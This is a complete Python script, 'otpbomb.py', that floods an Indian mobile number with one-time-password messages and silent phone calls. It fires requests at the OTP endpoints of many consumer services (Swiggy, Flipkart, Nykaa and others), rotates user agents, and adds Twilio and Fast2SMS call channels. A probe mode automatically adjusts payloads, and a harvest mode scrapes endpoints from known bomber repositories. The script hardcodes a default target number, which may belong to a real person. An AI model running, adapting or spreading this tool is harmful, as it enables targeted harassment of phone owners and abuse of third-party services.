#!/usr/bin/env python3
"""
otpbomb.py - dual-channel OTP/call bomber (+91). Run on a PC, not a datacenter IP.

  python otpbomb.py                     # bombs the default number
  python otpbomb.py --harvest           # pull fresh endpoints from repos
  python otpbomb.py --probe             # test + auto-fix payload shapes
  python otpbomb.py --list
  python otpbomb.py 9xxxxxxxxx -n 60    # any other number
"""
import argparse, csv, json, os, random, re, shutil, subprocess, sys, tempfile, threading, time
from datetime import datetime

import requests

DEFAULT_NUMBER = "7619906402"

CFG = "endpoints.json"
LOG = "otpbomb.csv"
LOCK = threading.Lock()
STATS = {}
SILENT = '<Response><Pause length="3"/></Response>'

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "okhttp/4.12.0",
]

# alive=false = confirmed dead on 2026-12-24. Probe decides the rest.
SEED = [
    {"name": "swiggy",       "url": "https://www.swiggy.com/dapi/auth/otp/send", "json": True,
     "data": {"mobile": "{phone}", "type": "phone"}, "expect": [200, 201, 202], "ok": [],
     "headers": {"Accept": "application/json", "Origin": "https://www.swiggy.com",
                 "Referer": "https://www.swiggy.com/"}, "alive": True},
    {"name": "flipkart",     "url": "https://www.flipkart.com/api/6/user/send-otp", "json": True,
     "data": {"phone": "{phone_e164}"}, "warmup": "https://www.flipkart.com/",
     "headers": {"x-user-agent": "Mozilla/5.0 FKUA/website/42/website/Desktop",
                 "Origin": "https://www.flipkart.com", "Referer": "https://www.flipkart.com/account/login"},
     "alive": True},
    {"name": "faasos",       "url": "https://www.faasos.com/api/v1/otp", "method": "GET",
     "data": {"phone": "{phone}"}, "expect": [200, 201, 202], "alive": True},
    {"name": "nykaa",        "url": "https://www.nykaa.com/appapi/v1/otp/send", "json": True,
     "data": {"phone": "{phone91}"}, "headers": {"Origin": "https://www.nykaa.com",
     "Referer": "https://www.nykaa.com/"}, "alive": True},
    {"name": "bigbasket",    "url": "https://www.bigbasket.com/api/v1/otp/send", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "bewakoof",     "url": "https://www.bewakoof.com/api/otp", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "meesho",       "url": "https://www.meesho.com/api/v1/otp/send", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "jiomart",      "url": "https://www.jiomart.com/api/otp", "json": True,
     "data": {"mobile": "{phone}"}, "alive": True},
    {"name": "bookmyshow",   "url": "https://in.bookmyshow.com/api/mobile/otp", "json": True,
     "data": {"phone": "{phone91}"}, "alive": True},
    {"name": "healthkart",   "url": "https://www.healthkart.com/api/v1/otp", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "lenskart",     "url": "https://www.lenskart.com/api/v1/otp", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "mobikwik",     "url": "https://www.mobikwik.com/api/v1/otp", "json": True,
     "data": {"phone": "{phone}"}, "alive": True},
    {"name": "zepto",        "url": "https://www.zeptonow.com/api/v1/auth/otp", "json": True,
     "data": {"phone": "{phone91}"}, "alive": True},
    {"name": "myntra",       "url": "https://www.myntra.com/gateway/v2/user/otp/send", "json": True,
     "data": {"mobile": "{phone91}"}, "alive": True},
    {"name": "jiosaavn",     "url": "https://www.jiosaavn.com/api.php?__call=user.sendOtp&_format=json&mobile={phone91}",
     "method": "GET", "data": {}, "alive": True},
    # confirmed dead 2026-12-24 - flip alive to true if they return
    {"name": "zomato",       "url": "https://www.zomato.com/php/send_otp.php", "data": {"phone": "{phone}", "type": "phone"}, "alive": False},
    {"name": "urbancompany", "url": "https://www.urbancompany.com/api/v1/otp", "json": True, "data": {"phone": "{phone91}"}, "alive": False},
    {"name": "licious",      "url": "https://www.licious.in/api/v1/otp", "json": True, "data": {"phone": "{phone91}"}, "alive": False},
    {"name": "netmeds",      "url": "https://www.netmeds.com/api/otp", "json": True, "data": {"mobile": "{phone}"}, "alive": False},
    {"name": "dominos",      "url": "https://www.dominos.co.in/api/v1/auth/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "groww",        "url": "https://groww.in/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "upstox",       "url": "https://api.upstox.com/v2/login/send-otp", "json": True, "data": {"mobile": "{phone91}"}, "alive": False},
    {"name": "pharmeasy",    "url": "https://pharmeasy.in/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "curefit",      "url": "https://www.cult.fit/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "countrydelight","url": "https://www.countrydelight.in/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "dunzo",        "url": "https://www.dunzo.com/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
    {"name": "rapido",       "url": "https://api.rapido.bike/api/v1/otp", "json": True, "data": {"phone": "{phone}"}, "alive": False},
]

BAD = ["invalid", "not a valid", "too many", "captcha", "required", "missing",
       "false", '"error"', "errorcode", "not found", "notfound", "maintenance"]

SHAPES = [("json", "{phone}"), ("json", "{phone91}"), ("form", "{phone}"), ("form", "{phone91}")]


# ------------------------------------------------------------------ config
def load_env(path=".env"):
    if os.path.exists(path):
        for line in open(path, encoding="utf-8"):
            line = line.strip()
            if line and not line.startswith("#") and "=" in line:
                k, v = line.split("=", 1)
                os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))


def norm(raw):
    d = re.sub(r"\D", "", raw)
    if len(d) == 12 and d.startswith("91"):
        d = d[2:]
    if len(d) != 10 or d[0] not in "6789":
        sys.exit(f"bad number: {raw!r} - need a 10-digit Indian mobile starting 6-9")
    return d


def render(s, p10):
    return (s.replace("{phone_e164}", "+91" + p10)
             .replace("{phone91}", "91" + p10)
             .replace("{phone}", p10))


def load():
    if not os.path.exists(CFG):
        for e in SEED:
            e.setdefault("kind", "sms")
            e.setdefault("ok_hits", 0)
            e.setdefault("fails", 0)
        save(SEED)
        print(f"created {CFG}")
        return SEED
    return json.load(open(CFG, encoding="utf-8"))


def save(eps):
    json.dump(eps, open(CFG, "w", encoding="utf-8"), indent=2)


# ------------------------------------------------------------------ senders
def hdrs(ep):
    h = {"User-Agent": random.choice(UA),
         "Accept": "application/json, text/plain, */*",
         "Accept-Language": "en-IN,en;q=0.9"}
    h.update(ep.get("headers", {}))
    return h


def fire_endpoint(ep, p10, s, shape=None):
    url = render(ep["url"], p10)
    fmt = shape[1] if shape else ("{phone91}" if ep.get("json") and "91" in str(ep.get("data")) else "{phone}")
    data = {k: render(str(v).replace("{phone91}", fmt).replace("{phone}", fmt), p10)
            for k, v in ep.get("data", {}).items()}
    use_json = shape[0] == "json" if shape else ep.get("json", False)

    if ep.get("warmup") and not s.cookies:
        try:
            s.get(ep["warmup"], headers=hdrs(ep), timeout=10)
        except requests.RequestException:
            pass

    kw = {"timeout": 12, "allow_redirects": True, "headers": hdrs(ep)}
    kw["json" if use_json else "data"] = data
    try:
        r = s.request(ep.get("method", "POST"), url, **kw)
    except requests.RequestException as e:
        return False, f"net:{type(e).__name__}"

    if r.status_code not in ep.get("expect", [200, 201, 202]):
        return False, f"http:{r.status_code}"
    body = r.text[:4000].lower()
    if not body.strip():
        return True, "ok-empty"
    for b in ep.get("bad", BAD):
        if b in body:
            return False, f"bad:{b}"
    for g in ep.get("ok", []):
        if g in body:
            return True, "ok"
    if "html" in r.headers.get("content-type", "") and "json" in body[:200]:
        return True, "ok-json"
    return (not ep.get("ok")), f"unverified:{r.status_code}"


def fire_fast2sms(p10):
    try:
        r = requests.post("https://www.fast2sms.com/dev/voice",
                          headers={"authorization": os.environ["FAST2SMS_KEY"]},
                          json={"route": "voice", "numbers": p10,
                                "voice_file_id": os.environ["FAST2SMS_FILE_ID"],
                                "language": os.getenv("FAST2SMS_LANG", "hi")}, timeout=20)
    except requests.RequestException as e:
        return False, f"net:{type(e).__name__}"
    ok = r.status_code == 200 and '"return":true' in r.text.replace(" ", "")
    return ok, "ok" if ok else f"http:{r.status_code}"


def fire_twilio(p10, ring=6.0):
    from twilio.rest import Client
    c = Client(os.environ["TWILIO_SID"], os.environ["TWILIO_TOKEN"])
    try:
        call = c.calls.create(to="+91" + p10, from_=os.environ["TWILIO_FROM"],
                              twiml=SILENT, timeout=20)
    except Exception as e:
        return False, f"twilio:{type(e).__name__}"
    time.sleep(ring)
    try:
        call.update(status="completed")
    except Exception:
        pass
    return True, "ok"


def fire(ch, p10, s, ring):
    kind, ep = ch
    if kind == "ep":
        return fire_endpoint(ep, p10, s)
    if kind == "fast2sms":
        return fire_fast2sms(p10)
    return fire_twilio(p10, ring)


# ------------------------------------------------------------------ probe
def probe(p10):
    eps = load()
    live = 0
    print(f"probing {len(eps)} endpoints\n")
    for ep in eps:
        ok, detail = False, "skip"
        if ep.get("alive") is False:
            detail = "dead(skipped)"
        else:
            with requests.Session() as s:
                ok, detail = fire_endpoint(ep, p10, s)
                if not ok:
                    for shape in SHAPES:
                        time.sleep(1.2)
                        ok2, d2 = fire_endpoint(ep, p10, s, shape)
                        if ok2:
                            ok, detail = ok2, d2
                            ep["json"] = (shape[0] == "json")
                            ep["data"] = {k: shape[1] for k in ep.get("data", {})} or {"phone": shape[1]}
                            break
        ep["alive"] = ok
        ep["fails"] = 0 if ok else ep.get("fails", 0) + 1
        ep["ok_hits"] = ep.get("ok_hits", 0) + (1 if ok else 0)
        ep["last_check"] = datetime.now().isoformat(timespec="seconds")
        live += ok
        print(f"  {'PASS' if ok else 'FAIL'} {ep['name']:<16} {detail}")
        time.sleep(random.uniform(1.2, 2.5))
    save(eps)
    print(f"\n{live} alive -> {CFG}")


# ------------------------------------------------------------------ harvest
REPOS = ["https://github.com/Anon4You/LaudaLe",
         "https://github.com/utsanjan/Tsunami-Bomber",
         "https://github.com/Bhai4You/otpbomber"]
SKIP = ("github", "githubusercontent", "w3.org", "schema.org", "googleapis", "gstatic",
        "jsdelivr", "unpkg", "jquery", "cloudflare", "sentry", "npmjs", "imgur",
        "bit.ly", "play.google", "apple.com", "wikipedia", "fonts.")
HINT = re.compile(r"(otp|login|auth|verify|send|register|signup|voice|call|acct|user)", re.I)
URL = re.compile(r"https?://[^\s\"'`<>)\]\\]+")


def harvest():
    if not shutil.which("git"):
        sys.exit("git not found - install git, or copy URLs into endpoints.json by hand")
    found = {}
    tmp = tempfile.mkdtemp()
    for repo in REPOS:
        dest = os.path.join(tmp, repo.rsplit("/", 1)[-1])
        print(f"cloning {repo} ...")
        r = subprocess.run(["git", "clone", "-q", "--depth", "1", repo, dest],
                           capture_output=True, text=True)
        if r.returncode:
            print(f"  failed: {r.stderr.strip()[:120]}")
            continue
        for root, _, files in os.walk(dest):
            for fn in files:
                if not fn.endswith((".go", ".sh", ".js", ".py", ".php", ".json", ".java", ".kt", ".ts")):
                    continue
                try:
                    text = open(os.path.join(root, fn), encoding="utf-8", errors="ignore").read()
                except OSError:
                    continue
                for u in URL.findall(text):
                    u = u.rstrip(".,;")
                    if any(s in u for s in SKIP) or not HINT.search(u):
                        continue
                    if u.count("/") < 4:
                        continue
                    found.setdefault(u, fn)

    eps = load()
    names = {e["url"] for e in eps}
    added = 0
    for u in found:
        if u in names:
            continue
        eps.append({"name": "h_" + re.sub(r"\W+", "", u.split("//")[1])[:14],
                    "url": u, "json": True, "data": {"phone": "{phone}"},
                    "alive": True, "ok_hits": 0, "fails": 0, "harvested": True})
        added += 1
    save(eps)
    shutil.rmtree(tmp, ignore_errors=True)
    print(f"\nadded {added} candidates (total {len(eps)}) - now run --probe")


# ------------------------------------------------------------------ bomb
def api_channels():
    ch = []
    if os.getenv("FAST2SMS_KEY") and os.getenv("FAST2SMS_FILE_ID"):
        ch.append(("fast2sms", None))
    if os.getenv("TWILIO_SID") and os.getenv("TWILIO_FROM") and os.getenv("TWILIO_TOKEN"):
        ch.append(("twilio", None))
    return ch


def build_channels(kinds):
    eps = [e for e in load() if e.get("alive", True)]
    ch = []
    if "sms" in kinds:
        ch += [("ep", e) for e in eps if e.get("kind", "sms") == "sms"]
    if "call" in kinds:
        ch += [("ep", e) for e in eps if e.get("kind") == "call"]
        ch += api_channels()
    return ch


def bomb(p10, count, threads, delay, kinds, ring):
    chans = build_channels(kinds)
    if not chans:
        sys.exit("no live channels - run --probe first")
    print(f"target +91{p10} | {count} shots | {len(chans)} channels\n")

    w = csv.writer(open(LOG, "a", newline="", encoding="utf-8"))
    w.writerow(["time", "number", "channel", "result"])
    n = [0]

    def worker():
        while True:
            with LOCK:
                if n[0] >= count:
                    return
                n[0] += 1
                i = n[0]
            ch = random.choice(chans)
            label = ch[1]["name"] if ch[0] == "ep" else ch[0]
            with requests.Session() as s:
                ok, detail = fire(ch, p10, s, ring)
            with LOCK:
                STATS["ok" if ok else "fail"] = STATS.get("ok" if ok else "fail", 0) + 1
                w.writerow([datetime.now().isoformat(timespec="seconds"), p10, label, detail])
                print(f"[{i:>3}/{count}] {'OK  ' if ok else 'fail'} {label:<18} {detail}")
            time.sleep(random.uniform(*delay))

    ts = [threading.Thread(target=worker) for _ in range(threads)]
    for t in ts: t.start()
    for t in ts: t.join()
    print(f"\nsent={STATS.get('ok', 0)} failed={STATS.get('fail', 0)} -> {LOG}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("number", nargs="?", default=DEFAULT_NUMBER)
    ap.add_argument("-n", "--count", type=int, default=40)
    ap.add_argument("-t", "--threads", type=int, default=4)
    ap.add_argument("--delay", nargs=2, type=float, default=[1.5, 3.5], metavar=("MIN", "MAX"))
    ap.add_argument("--kind", default="both", choices=["sms", "call", "both"])
    ap.add_argument("--ring", type=float, default=6.0)
    ap.add_argument("--probe", nargs="?", const=DEFAULT_NUMBER, metavar="NUMBER")
    ap.add_argument("--harvest", action="store_true")
    ap.add_argument("--list", action="store_true")
    a = ap.parse_args()

    load_env()
    if a.harvest:
        return harvest()
    if a.list:
        for e in load():
            print(f"{'LIVE' if e.get('alive') else 'dead':<5} {e.get('kind', 'sms'):<5} "
                  f"{e['name']:<18} hits={e.get('ok_hits', 0)} fails={e.get('fails', 0)}")
        return
    if a.probe:
        return probe(norm(a.probe))
    kinds = {"sms": {"sms"}, "call": {"call"}, "both": {"sms", "call"}}[a.kind]
    bomb(norm(a.number), a.count, a.threads, tuple(a.delay), kinds, a.ring)


if __name__ == "__main__":
    main()
